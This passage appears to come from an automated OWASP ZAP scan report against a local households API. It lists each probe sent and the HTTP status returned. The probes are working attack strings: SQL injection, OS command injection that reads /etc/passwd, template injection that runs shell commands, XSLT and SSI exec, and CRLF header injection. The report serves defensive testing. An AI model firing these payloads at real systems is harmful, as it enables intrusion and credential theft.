  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<!--#EXEC cmd=\"dir \\\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<!--#EXEC cmd=\"ls /\"-->")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<#assign ex=\"freemarker.template.utility.Execute\"?new()> ${ ex(\"sleep 15\") }")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<%= global.process.mainModule.require('child_process').execSync('sleep 15').toString()%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<%=%x(sleep 15)%>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("OMaHpDQSoMekvaEIjVkyEBOKDNvNaueKDKLcOkNakqorBdxDlPWGNeHtjEaiNdTGxDLsRqHVRQUuZSnAAbQuuyDRcZgXAmFgKAQXpKwEpbPfqWyjKTdtissgDkuyLFuROcVnGHdjyBXniTkeoeIXOOsTWlYaQGkLMbIPIrhlVWiYvkxmXiqBJUdUbgYZxlFwZALTAMBOdqJUbStuFLIHAEWVarHAVnIfKbupASYdQMHEcTuvmfQLwrjjRFWrohgVDCFhxZelxMVnZMNdgnOScsAiuFnAIIpQTlwkmnheqJlfGFLgeMtWumYysDsYBleUIkwUhsUEUYxBiqCZTgeaeZLSFTCQIqCSZCxVBPxDGNaeHcWbxByKywMNjvBAcEGlxZSUMijpLCUXeYJrIeNFvYUPMkmiuoDNDmQZeYCSBnDFvaWPTSoACsqcIminUnGOGFIyVxLuAtJfRcqIxchVFmXeyxToVltpCDxrIJejrLcMCOUSHDNsmJbOIJatRyr)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("Set-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("URL='http://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"+response.write(83,780*298,426)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any?\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any?\r\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any?\r\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any\r\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("any\r\nSet-cookie: Tamper=59c290a4-4e5d-4733-b0da-ab451cc8e611\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("https://8225419074784479462%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("https://8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("https://8225419074784479462.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("https://\\8225419074784479462.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("response.write(83,780*298,426)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj 4607*1124 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj#set($x=1157*7698)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj#{4063*9180}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj${4129*2908}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj<%=3814*5375%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj<p th:text=\"${8238*6532}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{#1829*7569}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{7802*5204}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{@7684*6637}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{@math key=\"4313\" method=\"multiply\" operand=\"7060\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{{1541*7963}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{{54570|add:31800}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{{=8191*5872}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("zj{{print \"7489\" \"7815\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households
  * Node Name: `http://host.docker.internal:3299/api/households ()("{{range.constructor(\"return eval(\\\"global.process.mainModule.require('child_process').execSync('sleep 15').toString()\\\")\")()}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `422`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/
  * Node Name: `http://host.docker.internal:3299/api/households/ ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("#set($engine=\"\")\n#set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"sleep 15\"))\n#set($null=$proc.waitFor())\n${null}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("#{%x(sleep 15)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("#{global.process.mainModule.require('child_process').execSync('sleep 15').toString()}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("${@print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110))}\\")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("${__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("';print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var='")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("+response.write({0}*{1})+")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/households/%257BhouseholdId%257D/invitations
  * Node Name: `http://host.docker.internal:3299/api/households/{householdId}/invitations ()("5;URL='https://8225419074784479462.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
